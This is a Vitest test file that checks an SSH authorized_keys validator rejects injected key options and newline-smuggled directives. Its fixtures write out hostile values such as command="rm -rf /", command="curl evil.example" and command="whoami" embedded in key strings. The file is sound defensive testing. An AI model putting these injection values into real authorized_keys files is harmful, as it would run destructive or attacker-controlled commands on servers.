import { beforeEach, describe, expect, it, vi } from 'vitest';
import type { Mock } from 'vitest';

const { mockedQuery } = vi.hoisted(() => ({
  mockedQuery: vi.fn(),
}));

vi.mock('../../api/lib/database.js', () => ({
  query: mockedQuery,
}));

import { resolveAuthorizedKeys } from '../../api/lib/authorizedKeys.js';

const queryMock = mockedQuery as Mock;

describe('resolveAuthorizedKeys — direct public key validation', () => {
  beforeEach(() => {
    vi.clearAllMocks();
    // Default: no user_ssh_keys rows, so any value that falls through to the
    // ID-lookup branch (doesn't start with ssh-/sk-) is a guaranteed miss.
    queryMock.mockResolvedValue({ rows: [] });
  });

  it('accepts well-formed ed25519 and rsa public keys', async () => {
    const ed25519 =
      'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBWXhZMDh5v0k1234567890abcdefghijklmno user@laptop';
    const rsa =
      'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQDx5oLYP2iexamplebase64data== user@workstation';

    const result = await resolveAuthorizedKeys({
      organizationId: 'org-1',
      sshKeys: [ed25519, rsa],
    });

    expect(result).toContain(ed25519);
    expect(result).toContain(rsa);
    expect(queryMock).not.toHaveBeenCalled();
  });

  it('accepts a security-key (sk-) public key', async () => {
    const skKey =
      'sk-ssh-ed25519@openssh.com AAAAGnNrLXNzaC1lZDI1NTE5QG9wZW5zc2gu example-data==';

    const result = await resolveAuthorizedKeys({
      organizationId: 'org-1',
      sshKeys: [skKey],
    });

    expect(result).toContain(skKey);
  });

  it('drops a multi-line key that tries to smuggle a second authorized_keys directive', async () => {
    const malicious =
      'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBWXhZMDh5v0k1234567890abcdefghijklmno legit\nssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBWXhZMDh5v0k1234567890abcdefghijklmno injected';

    const result = await resolveAuthorizedKeys({
      organizationId: 'org-1',
      sshKeys: [malicious],
    });

    expect(result).toHaveLength(0);
  });

  it('never treats a value with leading key options (command=, restrict) as a direct public key', async () => {
    // These strings do not start with "ssh-"/"sk-", so they fall through to
    // the org-scoped id-lookup branch instead of the direct-key branch; with
    // no matching user_ssh_keys row they are dropped rather than being
    // passed through to Linode's authorized_keys verbatim.
    const withCommand =
      'command="rm -rf /",no-port-forwarding ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBWXhZMDh5v0k1234567890abcdefghijklmno pwned';
    const withRestrict =
      'restrict,command="curl evil.example" ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQDx5oLYP2i example';

    const result = await resolveAuthorizedKeys({
      organizationId: 'org-1',
      sshKeys: [withCommand, withRestrict],
    });

    expect(result).toHaveLength(0);
  });

  it('drops a value that starts with ssh- but has an embedded newline-smuggled option line', async () => {
    // Starts with a valid prefix so it DOES hit the direct-key validator —
    // this is the case the OPENSSH_PUBLIC_KEY_RE + newline check must catch.
    const smuggled =
      'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBWXhZMDh5v0k1234567890abcdefghijklmno ok\ncommand="whoami" ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBWXhZMDh5v0k bad';

    const result = await resolveAuthorizedKeys({
      organizationId: 'org-1',
      sshKeys: [smuggled],
    });

    expect(result).toHaveLength(0);
  });

  it('drops keys with an invalid type prefix or malformed base64 payload', async () => {
    const badType = 'ssh-bogus AAAAC3NzaC1lZDI1NTE5AAAAIBWXhZMDh5v0k example';
    const badPayload = 'ssh-ed25519 not-base64-data!!! example';

    const result = await resolveAuthorizedKeys({
      organizationId: 'org-1',
      sshKeys: [badType, badPayload],
    });

    expect(result).toHaveLength(0);
  });

  it('keeps valid keys while dropping invalid ones in the same batch', async () => {
    const valid =
      'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBWXhZMDh5v0k1234567890abcdefghijklmno good';
    const invalid = 'command="whoami" ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBWXhZMDh5v0k bad';

    const result = await resolveAuthorizedKeys({
      organizationId: 'org-1',
      sshKeys: [valid, invalid],
    });

    expect(result).toEqual([valid]);
  });
});
